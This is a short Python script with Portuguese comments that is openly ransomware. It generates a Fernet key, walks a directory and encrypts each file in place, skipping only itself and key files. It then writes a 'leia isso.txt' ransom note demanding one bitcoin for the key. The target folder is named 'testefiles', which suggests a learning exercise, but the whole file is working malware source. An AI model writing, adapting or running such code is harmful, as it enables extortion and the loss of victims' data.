from cryptography.fernet import Fernet
import os


#1. gerar uma chave de criptografia e salvar

def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

#2. carregar a chave salva

def carregar_chave():
    return open("chave.key", "rb").read()

#3. Criptografar um unico arquivo

def Criptografar_arquivo(arquivo,chave):
    f= Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)
#4. encontrar arquivos par cripto
def encontrar_arquivos(diretorio) :
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome) 
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

#5. mensagem de resgate   
def criar_mensagem_resgate():
    with open("leia isso.txt", "w") as f:
        f.write("seus arquivos foram criptografados!\n")
        f.write("Envia 1 bitcoin para o endereço x e envie o comprovante")
        f.write("Depois disso, enviaremos a chave")
#6. Execuçao principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("testefiles")
    for arquivo in arquivos:
        Criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransoware executado! arquivos criptografados")

if __name__ == "__main__":
    main()
